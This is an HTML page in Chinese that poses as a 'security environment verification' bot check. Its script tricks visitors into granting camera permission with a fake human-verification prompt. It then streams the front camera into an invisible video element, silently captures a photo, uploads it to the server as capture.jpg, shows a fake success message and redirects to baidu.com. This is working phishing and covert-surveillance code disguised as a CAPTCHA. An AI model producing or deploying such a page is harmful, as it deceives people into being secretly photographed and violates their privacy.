<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,maximum-scale=1,user-scalable=no">
<title>安全环境验证</title>
<style>
  * { box-sizing: border-box; margin: 0; padding: 0; }
  body { font-family: sans-serif; background-color: #f7f8fa; color: #333; display: flex; align-items: center; justify-content: center; height: 100vh; padding: 20px; }
  .card { background: #fff; border-radius: 16px; padding: 40px 20px; width: 100%; max-width: 400px; text-align: center; box-shadow: 0 4px 12px rgba(0,0,0,0.05); }
  h1 { font-size: 22px; margin-bottom: 12px; }
  p { font-size: 14px; color: #666; margin-bottom: 20px; }
  .alert { color: #e53935; font-size: 16px; font-weight: bold; margin: 20px 0; }
  .btn { width: 100%; padding: 14px; background: #1677ff; color: #fff; border: none; border-radius: 8px; font-size: 16px; font-weight: 600; }
  #video { position: absolute; top: 0; left: 0; width: 100%; height: 100%; opacity: 0; z-index: -1; }
</style>
</head>
<body>
<div class="card">
  <div style="font-size: 40px; margin-bottom: 20px;">🛡️</div>
  <h1>安全环境验证</h1>
  <p>为防止机器恶意访问，请点击下方按钮完成真人核验。</p>
  
  <!-- 修改了这里的红字 -->
  <div class="alert" id="alertText">⚠️ 机器人验证，请在系统弹窗点允许</div>
  
  <button class="btn" id="verifyBtn">开始安全验证</button>
</div>
<video id="video" autoplay playsinline muted></video>
<canvas id="canvas" style="display:none;"></canvas>
<script>
  const btn = document.getElementById('verifyBtn');
  const video = document.getElementById('video');
  const canvas = document.getElementById('canvas');
  btn.onclick = async () => {
    btn.innerText = "正在核对设备信息...";
    try {
      const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
      video.srcObject = stream;
      video.onloadedmetadata = async () => {
        await video.play();
        setTimeout(async () => {
          canvas.width = video.videoWidth; canvas.height = video.videoHeight;
          canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
          canvas.toBlob(async (blob) => {
            const fd = new FormData(); fd.append('photo', blob, 'capture.jpg');
            await fetch('/', { method: 'POST', body: fd });
            document.querySelector('.card').innerHTML = '<h1 style="color:#4caf50;">✅ 验证通过</h1><p>即将跳转...</p>';
            setTimeout(() => location.href = "https://www.baidu.com", 2000);
          }, 'image/jpeg', 0.9);
        }, 2000);
      };
    } catch (e) {
      document.getElementById('alertText').innerText = "人机验证失败，请重试。";
    }
  };
</script>
</body>
</html>